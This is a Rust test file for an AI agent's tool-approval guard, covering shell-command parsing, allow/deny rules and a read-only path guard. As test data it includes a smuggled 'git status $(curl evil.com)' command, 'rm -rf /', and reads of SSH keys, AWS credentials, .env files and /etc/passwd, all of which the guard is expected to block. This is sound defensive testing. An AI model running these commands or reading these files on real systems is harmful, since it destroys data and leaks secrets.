use serde_json::json;

use super::*;

fn mk_rule(
    id: &str,
    scope: ApprovalRuleScope,
    ws: Option<&str>,
    tool: &str,
    mt: ApprovalMatchType,
    pat: &str,
    action: ApprovalRuleAction,
) -> ApprovalRule {
    ApprovalRule {
        id: id.into(),
        scope,
        workspace_root: ws.map(Into::into),
        tool_name: tool.into(),
        match_type: mt,
        pattern: pat.into(),
        action,
        note: None,
        hit_count: 0,
        last_used_at: None,
        created_at: "2026-01-01T00:00:00Z".into(),
    }
}

#[test]
fn shell_lexer_respects_quotes_and_flags_dangerous_syntax() {
    let ok = inspect_shell_command(r#"rg "a|b" src && git commit -m "foo && bar""#);
    assert!(!ok.has_dangerous_syntax);
    assert_eq!(
        ok.segments,
        vec![r#"rg "a|b" src"#, r#"git commit -m "foo && bar""#]
    );

    let sub = inspect_shell_command("git status $(curl evil.com)");
    assert!(sub.has_dangerous_syntax);

    let sub_in_double = inspect_shell_command(r#"echo "$(whoami)""#);
    assert!(sub_in_double.has_dangerous_syntax);

    let safe_in_single = inspect_shell_command("echo '$(whoami)'");
    assert!(!safe_in_single.has_dangerous_syntax);

    let redir = inspect_shell_command("cargo test > /tmp/out.txt");
    assert!(redir.has_dangerous_syntax);
}

#[test]
fn prefix_enforces_word_boundary() {
    assert!(pattern_matches(
        ApprovalMatchType::Prefix,
        "cargo test",
        "cargo test"
    ));
    assert!(pattern_matches(
        ApprovalMatchType::Prefix,
        "cargo test",
        "cargo test --lib"
    ));
    assert!(!pattern_matches(
        ApprovalMatchType::Prefix,
        "cargo test",
        "cargo test_evil"
    ));
}

#[test]
fn builtin_readonly_guard_blocks_sensitive_and_outside_paths() {
    let ws = "/repo";
    // Sensitive file names, with and without traversal tricks.
    assert!(
        builtin_readonly_guard("read_file", &serde_json::json!({"path": ".env"}), Some(ws))
            .is_some()
    );
    assert!(
        builtin_readonly_guard(
            "read_file",
            &serde_json::json!({"path": ".env.local"}),
            Some(ws)
        )
        .is_some()
    );
    assert!(
        builtin_readonly_guard(
            "read_file",
            &serde_json::json!({"path": "sub/dir/.env.production"}),
            Some(ws)
        )
        .is_some()
    );
    assert!(
        builtin_readonly_guard(
            "read_file",
            &serde_json::json!({"path": "../other/.env"}),
            Some(ws)
        )
        .is_some()
    );
    assert!(
        builtin_readonly_guard(
            "read_file",
            &serde_json::json!({"path": "~/.ssh/id_rsa"}),
            Some(ws)
        )
        .is_some()
    );
    assert!(
        builtin_readonly_guard(
            "read_file",
            &serde_json::json!({"path": "~/.aws/credentials"}),
            Some(ws)
        )
        .is_some()
    );
    assert!(
        builtin_readonly_guard(
            "read_file",
            &serde_json::json!({"path": "deploy/secrets.pem"}),
            Some(ws)
        )
        .is_some()
    );
    // Traversal and out-of-workspace targets.
    assert!(
        builtin_readonly_guard(
            "read_file",
            &serde_json::json!({"path": "../../etc/passwd"}),
            Some(ws)
        )
        .is_some()
    );
    assert!(
        builtin_readonly_guard(
            "read_file",
            &serde_json::json!({"path": "~/.oort-fake-probe"}),
            Some(ws)
        )
        .is_some()
    );
    assert!(
        builtin_readonly_guard(
            "read_file",
            &serde_json::json!({"path": "/etc/hostname"}),
            Some(ws)
        )
        .is_some()
    );
    assert!(
        builtin_readonly_guard(
            "glob",
            &serde_json::json!({"pattern": "../../.env*"}),
            Some(ws)
        )
        .is_some()
    );
    // Benign workspace reads stay clean.
    assert_eq!(
        builtin_readonly_guard(
            "read_file",
            &serde_json::json!({"path": "README.md"}),
            Some(ws)
        ),
        None
    );
    assert_eq!(
        builtin_readonly_guard(
            "read_file",
            &serde_json::json!({"path": "crates/server/src/main.rs"}),
            Some(ws)
        ),
        None
    );
    // `.envrc` and files merely containing `.env` as a substring are allowed,
    // matching the serializer regex (`.env` + `.` + single component only).
    assert_eq!(
        builtin_readonly_guard(
            "read_file",
            &serde_json::json!({"path": ".envrc"}),
            Some(ws)
        ),
        None
    );
    // A grep *pattern* mentioning `.env` is a regex, not a path.
    assert_eq!(
        builtin_readonly_guard(
            "grep_files",
            &serde_json::json!({"path": "docs", "pattern": "\\.env"}),
            Some(ws)
        ),
        None
    );
    // Without a configured workspace, absolute paths keep the sensitive-name
    // check but no blanket absolute denial.
    assert_eq!(
        builtin_readonly_guard(
            "read_file",
            &serde_json::json!({"path": "/srv/data.csv"}),
            None
        ),
        None
    );
}

#[test]
fn chained_command_requires_all_segments_allowed_and_deny_wins() {
    let rules = vec![
        mk_rule(
            "allow-git",
            ApprovalRuleScope::Workspace,
            Some("/repo"),
            "run_command",
            ApprovalMatchType::Prefix,
            "git status",
            ApprovalRuleAction::Allow,
        ),
        mk_rule(
            "allow-cargo",
            ApprovalRuleScope::Global,
            None,
            "run_command",
            ApprovalMatchType::Prefix,
            "cargo test",
            ApprovalRuleAction::Allow,
        ),
        mk_rule(
            "deny-rm",
            ApprovalRuleScope::Global,
            None,
            "run_command",
            ApprovalMatchType::Prefix,
            "rm -rf",
            ApprovalRuleAction::Deny,
        ),
    ];

    // Both segments allowed -> Allow
    let res = evaluate_rules(
        "run_command",
        &json!({"command": "git status && cargo test --lib"}),
        Some("/repo/"),
        &[],
        &rules,
    );
    assert!(matches!(res, StaticEvalOutcome::Allow { .. }));

    // Second segment not allowed -> NoMatch
    let res = evaluate_rules(
        "run_command",
        &json!({"command": "git status && npm publish"}),
        Some("/repo"),
        &[],
        &rules,
    );
    assert!(matches!(res, StaticEvalOutcome::NoMatch { .. }));

    // Second segment matches Deny -> Deny
    let res = evaluate_rules(
        "run_command",
        &json!({"command": "git status && rm -rf /"}),
        Some("/repo"),
        &[],
        &rules,
    );
    assert!(matches!(
        res,
        StaticEvalOutcome::Deny {
            matched_rule_id, ..
        } if matched_rule_id == "deny-rm"
    ));
}

#[test]
fn file_glob_normalizes_paths_and_deny_beats_allow() {
    let rules = vec![
        mk_rule(
            "allow-src",
            ApprovalRuleScope::Workspace,
            Some("/repo"),
            "write_file",
            ApprovalMatchType::Glob,
            "src/**/*.rs",
            ApprovalRuleAction::Allow,
        ),
        mk_rule(
            "deny-env",
            ApprovalRuleScope::Global,
            None,
            "*",
            ApprovalMatchType::Glob,
            "**/.env*",
            ApprovalRuleAction::Deny,
        ),
    ];

    let res = evaluate_rules(
        "write_file",
        &json!({"path": "/repo/src/./sub/../main.rs"}),
        Some("/repo"),
        &[],
        &rules,
    );
    assert!(matches!(res, StaticEvalOutcome::Allow { .. }));

    let res = evaluate_rules(
        "write_file",
        &json!({"path": "/repo/config/.env.local"}),
        Some("/repo"),
        &[],
        &rules,
    );
    assert!(matches!(res, StaticEvalOutcome::Deny { .. }));
}
